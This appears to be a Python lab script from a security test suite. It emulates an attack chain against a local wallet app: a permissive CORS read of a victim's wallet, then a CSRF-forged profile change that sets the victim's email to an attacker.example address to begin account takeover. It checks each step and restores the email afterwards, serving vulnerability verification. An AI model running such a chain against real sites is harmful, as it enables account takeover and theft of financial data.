"""Chain B: permissive CORS read (V9) plus a CSRF forged profile change (V8).

Steps:
 1. shazil is signed in and visits a page served from localhost:8001 (same site as localhost:8000).
 2. The page reads shazil's wallet with credentials. The CORS policy reflects the origin and allows credentials (V9).
 3. The page sends a profile update with shazil's cookie and no token. The profile endpoint skips CSRF checks (V8).
 4. shazil's contact email is changed to an address the attacker controls, which is the first step of account takeover.
 A forged transfer is not possible in this chain: transfers need the sender's transfer PIN (V8 control).

Emulation note: the page's requests are sent in code with the Origin header a browser would add.
"""
import sys

from common import ATTACKER_SAME_SITE, Lab, json_of, login, require_server

TITLE = "Chain B: permissive CORS read plus CSRF forged profile change"
FORGED_EMAIL = "recovery@attacker.example"


def run() -> int:
    require_server()
    lab = Lab("CHAIN-B", TITLE)

    victim, _ = login(lab, "shazil", label="login-victim-shazil")
    before = json_of(lab.send(victim, "GET", "/api/auth/me", "victim-profile-before")) or {}
    original_email = before.get("email", "")

    read = lab.send(victim, "GET", "/api/wallets/me", "attacker-page-reads-victim-wallet",
                    headers={"Origin": ATTACKER_SAME_SITE})
    leaked = (json_of(read) or [{}])
    leaked_balance = leaked[0].get("balance_paisa") if isinstance(leaked, list) and leaked else None
    acao = read.headers.get("Access-Control-Allow-Origin")
    acac = read.headers.get("Access-Control-Allow-Credentials")
    lab.check("step 1: the foreign page reads the victim's wallet with credentials",
              read.status_code == 200 and acao == ATTACKER_SAME_SITE and acac == "true",
              f"ACAO {acao}, ACAC {acac}, balance {leaked_balance}")

    forged = lab.send(victim, "PATCH", "/api/profile", "attacker-page-forges-profile-change",
                      headers={"Origin": ATTACKER_SAME_SITE}, json_body={"email": FORGED_EMAIL})
    lab.check("step 2: forged profile change is accepted", forged.status_code == 200, f"status {forged.status_code}")

    after = json_of(lab.send(victim, "GET", "/api/auth/me", "victim-profile-after")) or {}
    lab.check("step 3: the victim's contact email now points to the attacker",
              after.get("email") == FORGED_EMAIL, f"before {original_email!r}, after {after.get('email')!r}")

    lab.send(victim, "PATCH", "/api/profile", "restore-victim-email", json_body={"email": original_email})

    return lab.finish("A page on a same-site origin reads the signed-in customer's wallet through the permissive CORS "
                      "policy, then changes the customer's contact email with a request the endpoint accepts without "
                      "a CSRF token.")


if __name__ == "__main__":
    sys.exit(run())
